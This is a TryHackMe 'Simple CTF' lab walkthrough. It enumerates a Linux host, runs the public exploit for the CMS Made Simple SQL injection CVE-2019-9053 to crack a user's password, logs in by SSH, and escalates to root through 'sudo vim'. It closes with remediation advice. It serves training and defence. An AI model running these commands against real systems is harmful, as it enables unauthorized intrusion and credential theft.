# TryHackMe: Simple CTF

| Field | Details |
|---|---|
| **Platform** | [TryHackMe](https://tryhackme.com/room/easyctf) |
| **Author** | obskurus ([tryhackme.com/p/obskurus](https://tryhackme.com/p/obskurus)) |
| **Difficulty** | Easy |
| **OS** | Linux (Ubuntu) |
| **Topics** | Non-Standard SSH Ports, CMS Made Simple SQLi (`CVE-2019-9053`), `sudo vim` Escalation |
| **Tools** | `nmap`, `gobuster`, `python`, `ssh`, `vim` |

---

## Table of Contents
1. [Reconnaissance](#1-reconnaissance)
2. [Web Enumeration & Vulnerability Identification](#2-web-enumeration--vulnerability-identification)
3. [Exploitation: `CVE-2019-9053` (SQL Injection)](#3-exploitation-cve-2019-9053-sql-injection)
4. [SSH Access & User Flag](#4-ssh-access--user-flag)
5. [Privilege Escalation (`sudo vim`)](#5-privilege-escalation-sudo-vim)
6. [Remediation & Defensive Notes](#6-remediation--defensive-notes)

---

## 1. Reconnaissance

Scan all TCP ports to avoid missing services on non-standard ports:

```bash
nmap -sC -sV -p- --min-rate 1000 -oN simplectf.nmap <TARGET_IP>
```

### Discovered Services

| Port | State | Service | Version / Notes |
|---|---|---|---|
| `21/tcp` | Open | FTP | `vsftpd 3.0.3` (Anonymous login enabled; contains `ForMitch.txt`) |
| `80/tcp` | Open | HTTP | `Apache httpd 2.4.18` (Ubuntu) |
| `2222/tcp` | Open | SSH | `OpenSSH 7.2p2` (Non-standard SSH port) |

Checking anonymous FTP reveals a note (`ForMitch.txt`) hinting at a weak password for user `mitch`.

---

## 2. Web Enumeration & Vulnerability Identification

Port `80` shows a default Apache landing page. Enumerate directories with `gobuster`:

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 40
```

`gobuster` discovers **`/simple`**. Visiting `http://<TARGET_IP>/simple` reveals a site running **CMS Made Simple version 2.2.8** (visible in the footer).

Checking public advisories for `CMS Made Simple 2.2.8` identifies **CVE-2019-9053** — an unauthenticated time-based blind SQL injection in the `News` module (`m1_idlist` parameter), tracked as Exploit-DB `46635`.

---

## 3. Exploitation: `CVE-2019-9053` (SQL Injection)

Run the `CVE-2019-9053` exploit script against `http://<TARGET_IP>/simple` with `--crack` and `rockyou.txt` to extract the salted password hash and crack it:

```bash
python 46635.py -u http://<TARGET_IP>/simple --crack -w /usr/share/wordlists/rockyou.txt
```

The script extracts the admin/user record from the database:
- **Username:** `mitch`
- **Cracked Password:** `secret`

---

## 4. SSH Access & User Flag

Connect via SSH on the non-standard port `2222` using `mitch`'s credentials:

```bash
ssh mitch@<TARGET_IP> -p 2222
```

Verify the user directory and retrieve `user.txt`:

```bash
ls -la
cat user.txt
```

```text
[Redacted: user.txt]
```

Checking `/home` also confirms the presence of a second user (`sunbath`).

---

## 5. Privilege Escalation (`sudo vim`)

Check `mitch`'s `sudo` privileges:

```bash
sudo -l
```

```text
User mitch may run the following commands on Machine:
    (root) NOPASSWD: /usr/bin/vim
```

Because `vim` can spawn subshells (`:sh` or `:!bash`), running it with `sudo` immediately provides a root shell (per **GTFOBins**):

```bash
sudo vim -c ':sh'
```

Verify elevated privileges and read the root flag:

```bash
id
# uid=0(root) gid=0(root) groups=0(root)
cat /root/root.txt
```

```text
[Redacted: root.txt]
```

---

## 6. Remediation & Defensive Notes

* **Patch Vulnerable CMS Components:** Upgrade CMS Made Simple beyond `2.2.10` to remediate **CVE-2019-9053**, and enforce parameterized SQL queries to prevent blind SQLi.
* **Enforce Strong Passwords & Disable Anonymous FTP:** Replace weak passwords (`secret`), disable anonymous FTP if unnecessary, and avoid password reuse across CMS accounts and OS SSH logins.
* **Restrict Interactive Binaries in `sudoers`:** Never grant `NOPASSWD` `sudo` access to editors or pagers (`vim`, `nano`, `less`). Use `sudoedit` for restricted file edits instead.
